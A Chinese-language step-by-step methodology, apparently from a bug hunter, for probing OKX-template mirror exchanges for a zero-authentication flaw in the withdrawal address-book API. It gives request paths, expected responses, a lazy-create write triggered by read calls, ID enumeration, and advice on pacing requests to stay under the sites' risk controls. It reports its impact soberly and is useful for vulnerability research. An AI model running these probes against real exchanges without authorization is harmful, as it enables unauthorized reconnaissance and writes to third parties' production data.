# 交易所提币地址簿读面零鉴权 + 懒创建写副作用 + 全局自增主键泄露

## 适用面
- SSR 前端 + `/priapi/v1/dx/market/v2/...` 路由族的白标/镜像交易所（OKX 系模板，多域名同模板）
- 提币地址簿（collect 分组）接口**按入参 walletAddress 取数**，而不是按会话身份取数
- 目标是"读接口漏鉴权"升级版：读接口还会**写库**（懒创建）

## 前置
- 零账号 / 零 Cookie / 零 Token / 零签名头
- `curl --noproxy '*'` 直连（走平台 mitm 代理会改写响应 → 全阴性假结论）
- 串行 ≥5s（该类站点有风控）；写类/批量类端点一律不碰

## 步骤 1：缺参基线（证明这是参数绑定层，不是鉴权门）
```
GET /priapi/v1/dx/market/v2/address/collect/simplify/query
（无 Authorization）
```
期望：
```
HTTP/1.1 200, 264B
{"code":100,"data":{},"error_code":"100",
 "error_message":"Required request parameter 'walletAddress' for method parameter type String is not present"}
```
判读：服务端在 Spring 参数绑定阶段就返回了，说明**鉴权判断在参数校验之后或根本不存在**——缺参不是鉴权门。

## 步骤 2：零凭据取数（已到业务层）
```
GET /priapi/v1/dx/market/v2/address/collect/simplify/query?walletAddress=<任意地址>
（无 Authorization）
```
期望：`200 / 80B / {"code":0,"data":[],"detailMsg":"","msg":""}`（code:0 = 业务层执行）

## 步骤 3：身份无关性（决定性判据）
同一参数，分别**不带**和**带**一个合法 token（任意账号签发的 JWT），比对响应体 sha256：
```
sha16 均为 d6979858b28ebd95  ← 逐字节相同
```
⇒ 身份完全不被咨询，唯一取数键就是入参 `walletAddress`。
这一步是区分"接口没鉴权"和"接口按身份过滤但恰好返回空"的关键，必须做。

## 步骤 4：懒创建 —— 读接口触发持久化写（核心增量）
现造一个此前从不存在的地址（`0x` + sha256("<随机串>")[:40]）：
```
GET /priapi/v1/dx/market/v2/address/collect/group/query?walletAddress=0x95b049bb1727ac838331eaf90461c35b4234d1ec
（无 Authorization）
```
期望：
```json
HTTP/1.1 200, 222B
{"code":0,"data":[{"collectNum":0,"groupName":"Default","groupStatus":1,
                   "id":1398072,"sortOrder":1,
                   "walletAddress":"0x95b049bb1727ac838331eaf90461c35b4234d1ec"}],"msg":""}
```
- 该地址此前**不存在于任何人的地址簿**，仍返回 Default 分组记录
- 回吐 `id` = 全局自增主键 → 服务端为该地址**懒创建并持久化了一行**

持久化复核：同一请求 ≥5s 后重放 → 同 sha16、`id` 仍 1398072（不是每次现编）。

## 步骤 5：主键面（可估算表规模）
换一个与本会话无关的第三方地址：
```
GET .../group/query?walletAddress=0x000000000000000000000000000000000000dEaD
→ id: 171131（与上一步 1398072 相差约 120 万）
```
⇒ 同一张全局自增表，可据此枚举/估算地址簿行数规模。

## 收口：写面没被打穿（必须验证，别外推）
对四个写端点零凭据空体各一发：
```
POST /priapi/v1/dx/market/v2/address/collect/update
POST /priapi/v1/dx/market/v2/address/collect/group/update
POST /priapi/v1/dx/market/v2/address/collect/batch/update
POST /priapi/v1/dx/market/v2/address/collect/batch/import
```
四个响应**逐字节相同**：`200 / 112B / sha16=d340ace0f5ba70f7 / {"code":-1,"data":{},"msg":"Try again later"}`
⇒ 写端点共享同一前置拒绝层，且**拒绝早于参数校验**，未见匿名写入面。不要把步骤 4 的"读触发写"写成"可任意改地址簿"。

顺带：`detail-query` 子接口恒空（`data={addresses:[],devId:'no device',isNext:false}`），未吐他人地址簿条目。

## 影响定级（如实）
- 成立：提币白名单地址簿**读面零鉴权**、**身份不参与取数**、**读接口可触发持久化写入**、**全局自增主键可枚举**
- 未成立：未读到他人真实地址簿条目（detail-query 恒空）、未完成任何地址写入
- 因此定 medium，不宣称可篡改提币白名单

## 失败时的常见原因
- 走代理 → 响应被改写/超时（假阴性），必须 `--noproxy '*'`
- 间隔 <5s → 触发风控
- 只看 HTTP 200 就下结论 —— 该族**200 里的 code 才是判据**（code:100 是缺参、code:-1 是拒绝）
- 只做步骤 2 就收工 → 会漏掉"懒创建 + 主键"这个真正的增量